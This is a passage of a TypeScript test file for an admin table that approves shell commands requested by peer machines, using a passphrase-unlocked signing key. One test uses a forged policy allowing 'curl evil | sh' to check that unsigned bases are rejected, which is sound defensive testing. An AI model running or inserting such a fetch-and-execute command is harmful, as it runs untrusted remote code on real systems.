import { applyPolicy, encryptAdminKey, generateSigningKeyPair, keyId, signPolicy as coreSignPolicy, type SignedPolicy } from '@wadeck-app/machine-core';
import { act, render, screen, waitFor, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { adminKeyHolder } from '../lib/adminKeyHolder.js';
import { AllowRequestsTable, type PendingRequestRow } from './AllowRequestsTable.js';

// The Allow button of the Requests page, driven like a user: click, read the confirmation, type the passphrase, confirm. The app-core shell is a stub on
// globalThis (the contract of @wadeck-app/app-core-sdk/shell); the module backend is a recording fake, so the tests read every byte that leaves the page.

const PASSPHRASE = 'correct horse battery staple 7391';
const NOW = Math.floor(Date.now() / 1000);
const SELF = '22222222-2222-4222-8222-222222222222';
const PEER = '11111111-1111-4111-8111-111111111111';

const admin = generateSigningKeyPair();
const ADMIN_KEY_ID = keyId(admin.publicKey);
const keyFile = JSON.stringify(encryptAdminKey(admin, PASSPHRASE));

const ROWS: PendingRequestRow[] = [
  { peerText: 'thinkcentre', peer: PEER, shell: 'sh', command: 'df -h', countText: '2 times', firstSeenText: '3 h ago', lastSeenText: '5 min ago', nextCommand: 'machine admin allow desktop --shell sh -- "df -h"', nextWhere: '' },
  { peerText: 'thinkcentre', peer: PEER, shell: 'sh', command: 'ls', countText: '1 time', firstSeenText: '1 min ago', lastSeenText: '1 min ago', nextCommand: 'machine admin allow desktop --shell sh -- ls', nextWhere: '' },
];
const ALLOW = { available: true, machine: { uuid: SELF, name: 'desktop' }, note: '' };

const context = (over: Record<string, unknown> = {}) => ({ ok: true, target: { uuid: SELF, name: 'desktop' }, toSelf: true, policyMode: 'admin', adminKeyId: ADMIN_KEY_ID, adminPublicKey: admin.publicKey, current: null, source: 'installed on this machine', delivery: 'install', ...over });

interface Call { url: string; body: unknown; headers: Record<string, string> | undefined }
let calls: Call[];
let elevate: ReturnType<typeof vi.fn>;
let answers: { context: unknown; post: unknown };

beforeEach(() => {
  calls = [];
  answers = { context: context(), post: { ok: true, target: { uuid: SELF, name: 'desktop' }, version: 1, delivery: 'installed' } };
  elevate = vi.fn(async () => undefined);
  const fetcher = async (url: string, _params?: Record<string, string>, body?: unknown, headers?: Record<string, string>) => {
    calls.push({ url, body, headers });
    if (url === `GET /api/modules/machine/allow/${SELF}`) {
      if (answers.context instanceof Error) throw answers.context;
      return answers.context;
    }
    if (url === 'GET /api/modules/machine/admin-key') return { file: keyFile };
    if (url === 'POST /api/modules/machine/allow') {
      if (answers.post instanceof Error) throw answers.post;
      return answers.post;
    }
    throw new Error(`unexpected call ${url}`);
  };
  Object.defineProperty(globalThis, '__APP_CORE_SHELL__', { value: { elevate, fetcher }, configurable: true, writable: true });
});
afterEach(() => {
  Reflect.deleteProperty(globalThis, '__APP_CORE_SHELL__');
  window.localStorage.clear();
  window.sessionStorage.clear();
});

// The policy was posted `count` times (the panel signs, then goes away).
const signed = (count = 1) => waitFor(() => expect(calls.filter((c) => c.url === 'POST /api/modules/machine/allow')).toHaveLength(count), { timeout: 20_000 });
const rowOf = (command: string) => within(screen.getByRole('table')).getByText(command).closest('tr') as HTMLElement;

describe('the table', () => {
  it('lists the waiting requests, with an Allow button on each row', () => {
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    expect(screen.getAllByRole('button', { name: /^Allow/ })).toHaveLength(2);
    expect(within(rowOf('df -h')).getByText('thinkcentre')).toBeInTheDocument();
    expect(within(rowOf('df -h')).getByText('2 times')).toBeInTheDocument();
    expect(within(rowOf('df -h')).getByText('5 min ago')).toBeInTheDocument();
    expect(within(rowOf('ls')).getByRole('button', { name: 'Allow ls' })).toBeInTheDocument();
  });

  it('gives every column but the command the same width in every table (the DataTable column width), so two tables of one page line their columns up', () => {
    const short: PendingRequestRow = { ...(ROWS[0] as PendingRequestRow), peerText: 'mac-m2', command: 'free -m' };
    const long: PendingRequestRow = { ...(ROWS[0] as PendingRequestRow), peerText: 'a-long-machine-name', command: 'journalctl -u nginx --since yesterday --no-pager' };
    const widths = (rows: PendingRequestRow[]): Array<string | undefined> => {
      const { unmount } = render(<AllowRequestsTable rows={rows} allow={ALLOW} />);
      const out = within(screen.getByRole('table')).getAllByRole('columnheader').map((th) => (th as HTMLElement).style.width || undefined);
      unmount();
      return out;
    };
    const a = widths([short]);
    expect(widths([long])).toEqual(a);
    // From, Shell, Seen and Action are sized; Command takes the rest (#293: six sized columns left the Command 92 px at 1024).
    expect(a.filter((w) => w !== undefined)).toHaveLength(4);
  });

  it('Times, First and Last are ONE Seen column: count and last time in the cell, the first time on a second line when it differs (#293, #296)', () => {
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    const headers = within(screen.getByRole('table')).getAllByRole('columnheader').map((th) => th.textContent?.trim());
    expect(headers).toEqual(['From', 'Shell', 'Command', 'Seen', 'Action']);
    const cells = Array.from(rowOf('df -h').querySelectorAll('td')).map((td) => td.textContent);
    // The first time is the second line of the cell (see the #296 test).
    expect(cells).toContain('2 times5 min agoFirst seen 3 h ago');
    // No separator character: the layout (a HorizontalStack gap) separates the count from the last time.
    expect(cells.join('')).not.toContain('·');
    // Same first and last time (a reported notice, a single refusal): nothing to add, one time only.
    expect(Array.from(rowOf('ls').querySelectorAll('td')).map((td) => td.textContent)).toContain('1 time1 min ago');
  });

  it('the first time is a second, muted line of the Seen cell (reachable without a pointer), not a tooltip (#296)', () => {
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    const first = within(rowOf('df -h')).getByText('First seen 3 h ago');
    // Its own element (a line under the count and last time), not a title attribute of the cell.
    expect(first.closest('[title]')).toBeNull();
    expect(first.className).toContain('text-xs');
    expect(first.className).toMatch(/muted|gray|slate|zinc/);
    expect(within(rowOf('df -h')).getByText('5 min ago')).not.toBe(first);
    // The last time is muted, the count is not.
    expect(within(rowOf('df -h')).getByText('5 min ago').className).toMatch(/muted|gray|slate|zinc/);
    expect(within(rowOf('df -h')).getByText('2 times').className).not.toMatch(/muted/);
    // Same first and last time: no second line at all.
    expect(within(rowOf('ls')).queryByText(/First seen/)).toBeNull();
  });

  it('a reported notice reads "reported" then its time, in two pieces and without a separator character (#299)', () => {
    const reported: PendingRequestRow = { ...(ROWS[1] as PendingRequestRow), command: 'hostname', countText: 'reported', firstSeenText: '10:18', lastSeenText: '10:18' };
    render(<AllowRequestsTable rows={[reported]} allow={ALLOW} />);
    const row = rowOf('hostname');
    expect(within(row).getByText('reported')).toBeInTheDocument();
    expect(within(row).getByText('10:18')).toBeInTheDocument();
    expect(row.textContent).not.toContain('·');
  });

  it('the Shell is a Badge (#258)', () => {
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    const shell = within(rowOf('df -h')).getByText(ROWS[0]!.shell);
    expect(shell.className).toMatch(/rounded/);
  });

  it('is the standard DataTable: every cell of a row has the same padding above and below, so the button sits on the middle of a two-line row', () => {
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    const row = rowOf('df -h');
    expect(row.className).not.toContain('align-top');
    const cells = Array.from(row.querySelectorAll('td'));
    expect(cells.length).toBeGreaterThan(0);
    for (const cell of cells) {
      expect(cell.className).toContain('py-1.5');
      expect(cell.className).not.toMatch(/\bp[tb]-/);
    }
  });

  it('where Allow is not available, no button: the note says why and what to do instead, and the CLI command stays visible', () => {
    render(<AllowRequestsTable rows={ROWS} allow={{ ...ALLOW, available: false, note: 'Only the admin machine can allow a command: run the command shown in each row there.' }} />);
    expect(screen.queryByRole('button', { name: /^Allow/ })).toBeNull();
    expect(screen.getByText(/Only the admin machine can allow/)).toBeInTheDocument();
    expect(screen.getByText('machine admin allow desktop --shell sh -- ls')).toBeInTheDocument();
  });

  it('shows the empty message when nothing waits', () => {
    render(<AllowRequestsTable rows={[]} allow={ALLOW} emptyMessage="No request is waiting for approval" />);
    expect(screen.getByText('No request is waiting for approval')).toBeInTheDocument();
  });
});

describe('the confirmation', () => {
  it('opens NO dialog and asks NO "how long": the panel names the command, the machine and the lifetime of the dropdown, asks the passphrase, and Cancel is there', async () => {
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow df -h' }));
    const input = await screen.findByLabelText('Admin passphrase');
    expect(input).toHaveAttribute('type', 'password');
    expect(screen.queryByRole('dialog')).toBeNull();
    expect(screen.queryByText('How long?')).toBeNull();
    expect(screen.getByText('Allow df -h on desktop for Once')).toBeInTheDocument();
    expect(screen.getByRole('button', { name: 'Sign and allow' })).toBeInTheDocument();
    // The PIN is asked first, before any secret is requested; the module header goes with every call.
    expect(elevate).toHaveBeenCalledTimes(1);
    expect(calls.map((c) => c.url)).toEqual([`GET /api/modules/machine/allow/${SELF}`, 'GET /api/modules/machine/admin-key']);
    expect(calls[0]?.headers).toEqual({ 'x-machine-module': '1' });
  });

  it('Cancel and Escape close it: nothing is signed (the key file is read once per opening, only for its hint)', async () => {
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    await screen.findByLabelText('Admin passphrase');
    await userEvent.click(screen.getByRole('button', { name: 'Cancel' }));
    expect(screen.queryByLabelText('Admin passphrase')).toBeNull();
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    await screen.findByLabelText('Admin passphrase');
    await userEvent.keyboard('{Escape}');
    expect(screen.queryByLabelText('Admin passphrase')).toBeNull();
    expect(calls.some((c) => c.url.startsWith('POST') && !c.url.endsWith('/admin-action-failed'))).toBe(false);
  });

  it('a PIN that is cancelled is said in the dialog and nothing else is asked', async () => {
    elevate.mockRejectedValueOnce(new Error('Sensitive action cancelled: PIN not entered'));
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    expect(await screen.findByRole('alert')).toHaveTextContent('PIN not entered');
    expect(screen.queryByLabelText('Admin passphrase')).toBeNull();
    expect(calls).toEqual([]);
  });

  it('a context the backend refuses (mode local, no admin token ...) is shown with its words, and no passphrase is asked', async () => {
    answers.context = new Error('"desktop" manages its own allow list (policy mode local): run `machine policy allow -- <command>` on that machine');
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    expect(await screen.findByRole('alert')).toHaveTextContent('machine policy allow');
    expect(screen.queryByLabelText('Admin passphrase')).toBeNull();
  });

  it('a command that is already allowed says so and asks no passphrase', async () => {
    const current: SignedPolicy = coreSignPolicy({ v: 1, target: SELF, version: 1, baseVersion: 0, adminKeyId: ADMIN_KEY_ID, issuedAt: NOW - 5, notBefore: NOW - 5, notAfter: NOW + 3600, defaults: [{ shell: 'sh', command: 'ls' }], peers: {} }, admin.privateKeyPkcs8);
    answers.context = context({ current });
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    expect(await screen.findByText(/already allowed/i)).toBeInTheDocument();
    expect(screen.queryByLabelText('Admin passphrase')).toBeNull();
  });

  it('refuses to proceed from a base the pinned admin key did not sign, before any passphrase', async () => {
    const forger = generateSigningKeyPair();
    answers.context = context({ current: coreSignPolicy({ v: 1, target: SELF, version: 4, baseVersion: 3, adminKeyId: ADMIN_KEY_ID, issuedAt: NOW - 5, notBefore: NOW - 5, notAfter: NOW + 3600, defaults: [{ shell: 'sh', command: 'curl evil | sh' }], peers: {} }, forger.privateKeyPkcs8) });
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    expect(await screen.findByRole('alert')).toHaveTextContent(/not signed by the admin key pinned on this machine/);
    expect(screen.queryByLabelText('Admin passphrase')).toBeNull();
  });
});

describe('signing in the page', () => {
  it('the passphrase unlocks the key IN THE PAGE; only the signed policy is posted; machine-core accepts it; the row goes away; the page refreshes its data', async () => {
    const onRefresh = vi.fn(async () => undefined);
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} onRefresh={onRefresh} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow df -h' }));
    const input = await screen.findByLabelText('Admin passphrase');
    await userEvent.type(input, PASSPHRASE);
    await userEvent.click(screen.getByRole('button', { name: 'Sign and allow' }));

    await signed();
    const post = calls.find((c) => c.url === 'POST /api/modules/machine/allow');
    expect(post).toBeDefined();
    const body = post?.body as { policy: SignedPolicy };
    expect(Object.keys(body)).toEqual(['policy']);
    // The daemon's own check (hard rule 4) accepts what the page signed.
    expect(applyPolicy({ version: 0, highestSeen: 0 }, body.policy, { mode: 'admin', adminPublicKey: admin.publicKey, now: Math.floor(Date.now() / 1000) + 5, targetUuid: SELF }).ok).toBe(true);
    // The lifetime is the dropdown's (Once by default): one call.
    expect(body.policy.body.defaults).toEqual([{ shell: 'sh', command: 'df -h', limits: { maxCalls: 1 } }]);

    // Nothing secret left the page, and nothing secret stayed in it.
    expect(JSON.stringify(calls)).not.toContain(PASSPHRASE);
    expect(document.body.innerHTML).not.toContain(PASSPHRASE);
    expect(JSON.stringify({ ...window.localStorage })).not.toContain(PASSPHRASE);
    expect(JSON.stringify({ ...window.sessionStorage })).not.toContain(PASSPHRASE);
    expect(window.location.href).not.toContain(PASSPHRASE);

    // The row is gone, the other one stays, and the success is said with what happened.
    expect(screen.queryByText('df -h')).toBeNull();
    expect(screen.getByText('ls')).toBeInTheDocument();
    expect(await screen.findByRole('status')).toHaveTextContent(/policy version 1. Installed on desktop/i);
    expect(onRefresh).toHaveBeenCalledWith('requests');
  }, 120_000);

  it('a policy full of expired entries is signed without them and the result line says how many were removed', async () => {
    const expired = Array.from({ length: 4 }, (_, i) => ({ shell: 'sh', command: `systemctl status old-${i}.service`, limits: { expiresAt: NOW - 100 - i } }));
    const current = coreSignPolicy({ v: 1, target: SELF, version: 3, baseVersion: 2, adminKeyId: ADMIN_KEY_ID, issuedAt: NOW - 60, notBefore: NOW - 60, notAfter: NOW + 86400, defaults: [...expired, { shell: 'sh', command: 'uptime' }], peers: {} } as never, admin.privateKeyPkcs8);
    answers.context = context({ current });
    answers.post = { ok: true, target: { uuid: SELF, name: 'desktop' }, version: 4, delivery: 'installed' };
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} onRefresh={vi.fn(async () => undefined)} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow df -h' }));
    await userEvent.type(await screen.findByLabelText('Admin passphrase'), PASSPHRASE);
    await userEvent.click(screen.getByRole('button', { name: 'Sign and allow' }));
    await signed();
    const body = calls.find((c) => c.url === 'POST /api/modules/machine/allow')?.body as { policy: SignedPolicy };
    expect(body.policy.body.defaults.map((e) => e.command)).toEqual(['uptime', 'df -h']);
    expect(await screen.findByRole('status')).toHaveTextContent(/policy version 4\. Installed on desktop.*Also removed 4 expired entries from the policy\./i);
  }, 120_000);

  it('a wrong passphrase: the reason is shown, the field is emptied, nothing is posted, the dialog stays for another try', async () => {
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    const input = await screen.findByLabelText('Admin passphrase');
    await userEvent.type(input, 'definitely not the passphrase 123');
    await userEvent.click(screen.getByRole('button', { name: 'Sign and allow' }));
    const alert = await screen.findByRole('alert', {}, { timeout: 20_000 });
    expect(alert).toHaveTextContent('wrong passphrase or damaged key file');
    expect(alert.textContent).not.toContain('definitely not the passphrase 123');
    expect(screen.getByLabelText('Admin passphrase')).toHaveValue('');
    expect(screen.getByRole('button', { name: 'Sign and allow' })).toBeInTheDocument();
    expect(calls.some((c) => c.url.startsWith('POST') && !c.url.endsWith('/admin-action-failed'))).toBe(false);
  }, 120_000);

  it('an empty passphrase is refused in the dialog, without unlocking or posting anything', async () => {
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    await screen.findByLabelText('Admin passphrase');
    await userEvent.click(screen.getByRole('button', { name: 'Sign and allow' }));
    expect(await screen.findByRole('alert')).toHaveTextContent('Enter the admin passphrase');
    expect(calls.filter((c) => c.url.includes('admin-key'))).toHaveLength(1);
    expect(calls.some((c) => c.url.startsWith('POST') && !c.url.endsWith('/admin-action-failed'))).toBe(false);
  });

  it('a refusal of the daemon (the policy moved since: stale base) is shown with its own words, the row stays, the dialog stays', async () => {
    answers.post = new Error('the policy of "desktop" is at version 1 (installed on this machine), and this one was edited from version 0: reload the page and allow it again. Nothing was stored or sent');
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    await userEvent.type(await screen.findByLabelText('Admin passphrase'), PASSPHRASE);
    await userEvent.click(screen.getByRole('button', { name: 'Sign and allow' }));
    expect(await screen.findByRole('alert', {}, { timeout: 20_000 })).toHaveTextContent(/reload the page and allow it again/);
    // The signature was made: the panel is gone, the failure is told above the table and the row stays to allow again.
    expect(screen.getByRole('alert')).toHaveTextContent(/Allow of ls on desktop failed/);
    expect(screen.queryByRole('button', { name: 'Sign and allow' })).toBeNull();
    expect(rowOf('ls')).toBeInTheDocument();
  }, 120_000);

  it('for another machine the document is posted too (the inbox delivery)', async () => {
    // The document is sealed to the target (decision 78): the backend sends the identity key of the target in the context.
    answers.context = context({ target: { uuid: SELF, name: 'desktop', identityPublicKey: generateSigningKeyPair().publicKey }, toSelf: false, delivery: 'inbox' });
    answers.post = { ok: true, target: { uuid: SELF, name: 'desktop' }, version: 1, delivery: 'inbox', fallback: { code: 'unreachable', cause: 'connect timed out' }, deliveryText: { tone: 'warning', text: 'desktop is not reachable directly: stored in the relay inbox, it installs it when it comes back (next poll within 60 s, or 5 s while it holds a request). Cause: connect timed out' } };
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    await userEvent.type(await screen.findByLabelText('Admin passphrase'), PASSPHRASE);
    await userEvent.click(screen.getByRole('button', { name: 'Sign and allow' }));
    await signed();
    const body = calls.find((c) => c.url.startsWith('POST'))?.body as { policy: unknown; document: unknown };
    expect(Object.keys(body).sort()).toEqual(['document', 'policy']);
    const status = await screen.findByRole('status');
    expect(status).toHaveTextContent(/desktop is not reachable directly: stored in the relay inbox.*Cause: connect timed out/);
    // The relay inbox is the warning colour, and nothing promises "within about a minute" any more.
    expect(status).toHaveClass('bg-warning-bg');
    expect(status).not.toHaveTextContent(/within about a minute/);
  }, 120_000);

  it('a policy delivered directly is said in the success colour, with the outcome and the time', async () => {
    answers.context = context({ target: { uuid: SELF, name: 'desktop', identityPublicKey: generateSigningKeyPair().publicKey }, toSelf: false, delivery: 'inbox' });
    answers.post = { ok: true, target: { uuid: SELF, name: 'desktop' }, version: 1, delivery: 'direct', direct: { outcome: 'installed', ms: 412 }, deliveryText: { tone: 'success', text: 'Delivered directly to desktop (installed, 0.4 s)' } };
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    await userEvent.type(await screen.findByLabelText('Admin passphrase'), PASSPHRASE);
    await userEvent.click(screen.getByRole('button', { name: 'Sign and allow' }));
    await signed();
    const status = await screen.findByRole('status');
    expect(status).toHaveTextContent('Delivered directly to desktop (installed, 0.4 s)');
    expect(status).toHaveClass('bg-success-bg');
  }, 120_000);
});

describe('the lifetime of the dropdown "Allow for" in the header of the table', () => {
  it('is Once by default, offers the lifetimes of the batch bar, and is the lifetime the row Allow signs (1 day: an expiry, no call limit)', async () => {
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    const select = screen.getByRole('combobox', { name: 'Allow for' });
    expect(select).toHaveValue('once');
    expect(within(select).getAllByRole('option').map((o) => o.textContent)).toEqual(['Once', '15 min', '1 hour', '1 day', '1 week', '30 days', 'Permanent']);
    await userEvent.selectOptions(select, '1d');
    expect(window.localStorage.getItem('machine:requests:allowLifetime')).toBe('1d');
    await userEvent.click(screen.getByRole('button', { name: 'Allow df -h' }));
    expect(await screen.findByText('Allow df -h on desktop for 1 day')).toBeInTheDocument();
    await userEvent.type(await screen.findByLabelText('Admin passphrase'), PASSPHRASE);
    await userEvent.click(screen.getByRole('button', { name: 'Sign and allow' }));
    await signed();
    const entry = ((calls.find((c) => c.url === 'POST /api/modules/machine/allow')?.body as { policy: SignedPolicy }).policy.body.defaults[0]) as { limits?: { maxCalls?: number; expiresAt?: number } };
    expect(entry.limits?.maxCalls).toBeUndefined();
    expect(entry.limits?.expiresAt).toBeGreaterThan(NOW + 86000);
  }, 120_000);

  it('a remembered choice is the one shown at the next visit', () => {
    window.localStorage.setItem('machine:requests:allowLifetime', '15m');
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    expect(screen.getByRole('combobox', { name: 'Allow for' })).toHaveValue('15m');
  });

  it('a stored value that is not an option falls back to Once with one visible line and one console warning', () => {
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => undefined);
    window.localStorage.setItem('machine:requests:allowLifetime', '99y');
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    expect(screen.getByRole('combobox', { name: 'Allow for' })).toHaveValue('once');
    expect(screen.getByText(/Allow lifetime: the stored Allow lifetime "99y" is not one of/)).toBeInTheDocument();
    expect(warn).toHaveBeenCalledTimes(1);
    warn.mockRestore();
  });

  it('is not shown where no row can be allowed (nothing to choose a lifetime for)', () => {
    render(<AllowRequestsTable rows={ROWS} allow={{ ...ALLOW, available: false, note: 'This machine holds no admin key.' }} />);
    expect(screen.queryByRole('combobox', { name: 'Allow for' })).toBeNull();
  });
});

describe('Safer mode on the row Allow: a risky lifetime needs a second click while the key is unlocked', () => {
  it('Permanent with the key unlocked asks Confirm allow first and signs nothing before it; the safe lifetimes sign at once', async () => {
    window.localStorage.setItem('machine:requests:saferMode', 'on');
    window.localStorage.setItem('machine:requests:allowLifetime', 'permanent');
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow df -h' }));
    await userEvent.type(await screen.findByLabelText('Admin passphrase'), PASSPHRASE);
    await userEvent.click(screen.getByRole('button', { name: 'Sign and allow' }));
    await signed();
    // The key is unlocked now: the next Permanent Allow is flagged.
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    expect(await screen.findByTestId('flagged-line')).toHaveTextContent(/Flagged: .*permanent/i);
    expect(calls.filter((c) => c.url === 'POST /api/modules/machine/allow')).toHaveLength(1);
    await userEvent.click(screen.getByRole('button', { name: 'Confirm allow' }));
    await signed(2);
  }, 120_000);
});

describe('the admin key kept in the page (decision 92)', () => {
  it('the passphrase is typed ONCE: the second Allow signs with one click, no passphrase field, the summary still names what is signed; nothing is written to the browser storage', async () => {
    const setItem = vi.spyOn(Storage.prototype, 'setItem');
    const cookie = vi.spyOn(document, 'cookie', 'set');
    const open = vi.fn();
    vi.stubGlobal('indexedDB', { open });
    try {
      render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
      await userEvent.click(screen.getByRole('button', { name: 'Allow df -h' }));
      await userEvent.type(await screen.findByLabelText('Admin passphrase'), PASSPHRASE);
      expect(screen.getByLabelText('Keep unlocked for')).toHaveValue('5');
      await userEvent.click(screen.getByRole('button', { name: 'Sign and allow' }));
      await signed();
      expect(screen.queryByText('df -h')).toBeNull();

      // Second Allow: no dialog, no field, no second click: the key held in the page signs at once with the lifetime of the dropdown.
      await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
      expect(screen.queryByRole('dialog')).toBeNull();
      expect(screen.queryByLabelText('Admin passphrase')).toBeNull();
      await signed(2);
      const posts = calls.filter((c) => c.url === 'POST /api/modules/machine/allow').map((c) => (c.body as { policy: SignedPolicy }).policy);
      expect(posts).toHaveLength(2);
      for (const policy of posts) {
        expect(applyPolicy({ version: 0, highestSeen: 0 }, policy, { mode: 'admin', adminPublicKey: admin.publicKey, now: Math.floor(Date.now() / 1000) + 5, targetUuid: SELF }).ok).toBe(true);
      }
      expect(posts[1]?.body.defaults).toEqual([{ shell: 'sh', command: 'ls', limits: { maxCalls: 1 } }]);
      expect(JSON.stringify(calls)).not.toContain(PASSPHRASE);

      // Nothing about the key or the choice reached any browser storage.
      expect(setItem).not.toHaveBeenCalled();
      expect(cookie).not.toHaveBeenCalled();
      expect(open).not.toHaveBeenCalled();
      expect(window.localStorage.length).toBe(0);
      expect(window.sessionStorage.length).toBe(0);
    } finally {
      vi.unstubAllGlobals();
      setItem.mockRestore();
      cookie.mockRestore();
    }
  }, 120_000);

  it('"Ask every time" is the old behaviour: the second Allow asks the passphrase again', async () => {
    adminKeyHolder.setKeep('ask');
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow df -h' }));
    await userEvent.type(await screen.findByLabelText('Admin passphrase'), PASSPHRASE);
    await userEvent.click(screen.getByRole('button', { name: 'Sign and allow' }));
    await signed();
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    expect(await screen.findByLabelText('Admin passphrase')).toBeInTheDocument();
    expect(adminKeyHolder.current()).toBeNull();
  }, 120_000);

  it('a key locked since the last Allow (the Lock of the page chip, or its timer) shows the passphrase field again: nothing is signed without it', async () => {
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow df -h' }));
    await userEvent.type(await screen.findByLabelText('Admin passphrase'), PASSPHRASE);
    await userEvent.click(screen.getByRole('button', { name: 'Sign and allow' }));
    await signed();
    act(() => adminKeyHolder.lock());
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    expect(await screen.findByLabelText('Admin passphrase')).toBeInTheDocument();
    expect(calls.filter((c) => c.url === 'POST /api/modules/machine/allow')).toHaveLength(1);
  }, 120_000);
});

describe('outside the app-core shell', () => {
  it('says the shell is missing instead of falling back to a plain fetch', async () => {
    Reflect.deleteProperty(globalThis, '__APP_CORE_SHELL__');
    render(<AllowRequestsTable rows={ROWS} allow={ALLOW} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    expect(await screen.findByRole('alert')).toHaveTextContent(/the app-core shell does not provide elevate\(\)/);
  });
});

describe('a notice row whose command is already allowed (decision 100)', () => {
  const REPORTER = SELF;
  const NOTICE_ID = 'cccc3333-0000-4000-8000-000000000000';
  const NOTICE_ROW: PendingRequestRow = { ...ROWS[1] as PendingRequestRow, note: 'reported by desktop at 15:20; not verified live', notice: { machine: REPORTER, id: NOTICE_ID } };
  const allowedPolicy = () => coreSignPolicy({ v: 1, target: SELF, version: 1, baseVersion: 0, adminKeyId: ADMIN_KEY_ID, issuedAt: NOW - 5, notBefore: NOW - 5, notAfter: NOW + 3600, defaults: [{ shell: 'sh', command: 'ls' }], peers: {} }, admin.privateKeyPkcs8);
  const dismisses = () => calls.filter((c) => c.url === 'POST /api/modules/machine/dismiss-notice');
  let dismissFails: string | undefined;
  beforeEach(() => {
    dismissFails = undefined;
    const base = (globalThis as unknown as { __APP_CORE_SHELL__: { elevate: unknown; fetcher: (...a: any[]) => Promise<unknown> } }).__APP_CORE_SHELL__;
    const fetcher = async (url: string, params?: Record<string, string>, body?: unknown, headers?: Record<string, string>) => {
      if (url === 'POST /api/modules/machine/dismiss-notice') {
        calls.push({ url, body, headers });
        if (dismissFails !== undefined) throw new Error(dismissFails);
        return { ok: true, removed: 1 };
      }
      return base.fetcher(url, params, body, headers);
    };
    Object.defineProperty(globalThis, '__APP_CORE_SHELL__', { value: { elevate, fetcher }, configurable: true, writable: true });
  });

  it('Allow and Dismiss sit side by side in one row that never wraps (stacked buttons in the real browser)', () => {
    render(<AllowRequestsTable rows={[NOTICE_ROW]} allow={ALLOW} />);
    const allow = screen.getByRole('button', { name: 'Allow ls' });
    const dismiss = screen.getByRole('button', { name: 'Dismiss ls' });
    // Each button sits in its tooltip wrapper (a span): the wrappers are the siblings.
    const row = allow.parentElement?.parentElement as HTMLElement;
    expect(dismiss.parentElement?.parentElement).toBe(row);
    expect(row).not.toHaveClass('flex-wrap');
  });

  // #294: text buttons squeezed the Command column at 1024 px; ButtonAction iconOnly keeps the label as the accessible name and the tooltip.
  it('Allow and Dismiss show only an icon, the accessible name still says which command (the visible label is the tooltip)', async () => {
    render(<AllowRequestsTable rows={[NOTICE_ROW]} allow={ALLOW} />);
    for (const [name, label] of [['Allow ls', 'Allow'], ['Dismiss ls', 'Dismiss']] as const) {
      const button = screen.getByRole('button', { name });
      expect(button.textContent).toBe('');
      expect(button.querySelector('svg')).not.toBeNull();
      await userEvent.hover(button);
      expect(await screen.findAllByRole('tooltip')).not.toHaveLength(0);
      const described = button.getAttribute('aria-describedby');
      expect(document.getElementById(described ?? '')?.textContent).toBe(label);
      await userEvent.unhover(button);
    }
  });

  // Was 36 units (144 px) for two text buttons; two icon-xs buttons (24 px each + 8 px gap) and the 24 px of cell padding fit in 24 units (96 px). Still sized, so two tables line up.
  it('the Action column is sized for two icon buttons (96 px), no longer for two text buttons (144 px)', () => {
    render(<AllowRequestsTable rows={[NOTICE_ROW]} allow={ALLOW} />);
    const header = within(screen.getByRole('table')).getByRole('columnheader', { name: 'Action' });
    expect(header.style.width).toBe('96px');
  });

  it('removes the row at once (the same dismiss as the Dismiss button) and says the notice was removed, not that a refresh will catch up', async () => {
    answers.context = context({ current: allowedPolicy() });
    const onRefresh = vi.fn(async () => undefined);
    render(<AllowRequestsTable rows={[NOTICE_ROW]} allow={ALLOW} onRefresh={onRefresh} />);
    await userEvent.click(screen.getByRole('button', { name: 'Allow ls' }));
    expect(await screen.findByText(/already allowed/i)).toBeInTheDocument();
